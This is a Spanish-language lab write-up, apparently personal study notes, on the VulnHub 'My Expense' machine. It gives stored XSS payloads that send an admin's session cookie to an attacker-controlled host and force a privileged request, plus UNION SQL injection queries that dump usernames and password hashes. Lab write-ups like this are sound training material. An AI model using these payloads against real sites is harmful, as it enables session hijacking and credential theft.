---
tipo: fuente
autor: "VulnHub"
url: "https://www.vulnhub.com/entry/myexpense-1,405/"
formato: máquina
leido: 
aliases:
  - VulnHub My Expense
  - My Expense
tags:
  - dominio/web
  - plataforma/linux
---

# @vulnhub-myexpense

## De qué va

Máquina **My Expense** de VulnHub (Linux, Media), de puro **dominio web**: **XSS almacenado** roba la sesión del admin y, cuando el hijack falla, fuerza al admin a ejecutar la acción; después una **SQLi UNION** dumpea credenciales.

## Cadena en una línea

Login (`samuel` inactivo) → `/admin/admin.php` panel de usuarios → "Sign up" está `disabled` (lo quito en DevTools) → registro un user con **XSS almacenado** → cuando el admin abre `admin.php`, su navegador me manda la cookie → el hijack directo falla ("admin solo una sesión a la vez") → uso el **XSS para que el navegador del admin** active a `samuel` (`admin.php?id=11&status=active`) → entro como `samuel` → param `id` es **SQLi UNION** → dumpeo `user` → hash de `pbaudouin` → crackeo → aprobación conseguida.

## Acceso — bypass de disabled + XSS almacenado

> **Técnica:** [[MOC - XSS]] · [[XSS almacenado - robo de sesión]] · [[Bypass de restricción client-side (disabled/hidden)]]
>
> 1. El botón "Sign up" está `disabled` en el HTML → lo borro en DevTools y registro un user de prueba.
> 2. El nombre de usuario se refleja sin sanitizar en `admin.php` → **XSS almacenado**. Payload de exfiltración de cookie:
>    ```html
>    <script src="http://<ip>:8080/script.js"></script>
>    ```
>    ```javascript
>    new Image().src='http://<ip>:8080/?cookie='+document.cookie;
>    ```
> 3. **Confirma:** cuando el admin abre `admin.php`, recibo su `PHPSESSID`.

^acceso

## Pivote — forzar la acción del admin

> **Técnica:** [[MOC - XSS]] · [[XSS - acción forzada en el navegador de la víctima]]
>
> 1. Reusar la cookie falla: *"as an administrator, you can be authenticated only once a time"*.
> 2. En vez de robar la sesión, uso el **XSS para que el propio navegador del admin** dispare la acción privilegiada:
>    ```javascript
>    new Image().src='http://<ip>/admin/admin.php?id=11&status=active';
>    ```
>    → `samuel` pasa a **Active**. Logueo como `samuel`.
> 3. **Confirma:** panel de usuario accesible.

^pivote

## Explotación — SQLi UNION

> **Técnica:** [[MOC - SQL injection]] · [[SQLi UNION - extracción de datos]] · [[Cracking de hashes - matriz de referencia]]
>
> 1. El param `id` del aprobador es **SQLi**: `?id=2 UNION SELECT 1,database()` → `myexpense`.
> 2. `?id=2 UNION SELECT 1,GROUP_CONCAT(username,0x3a,password) FROM user` → `pbaudouin:<md5>`.
> 3. Crackeo el MD5 (hashes.com) → la cred del *financial approver*.
> 4. **Confirma:** reembolso aprobado; flag.

^explotacion

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[XSS almacenado - robo de sesión]] · [[XSS - acción forzada en el navegador de la víctima]] · [[SQLi UNION - extracción de datos]] (`probado:` → fecha real **solo si lo corrí**, `contexto: vulnhub-myexpense`)
- [ ] Candidato a zettel: **cuando el session hijack falla (sesión única), usar el XSS para forzar la acción** en el navegador de la víctima en vez de robar la cookie. Enlace naranja arriba.
- [ ] Candidato a fila de matriz (`[[MOC - XSS]]`): **bypass de `disabled`/`hidden`** del lado cliente (DevTools) para habilitar funcionalidad.

## Notas

Box 100% web, buena lección de **XSS como ejecución en el navegador ajeno**: cuando el robo de cookie choca con "una sola sesión de admin", el XSS igual sirve — le hacés disparar al admin la petición privilegiada (activar a `samuel`). Cierra con **SQLi UNION** clásica para dumpear el hash del aprobador.
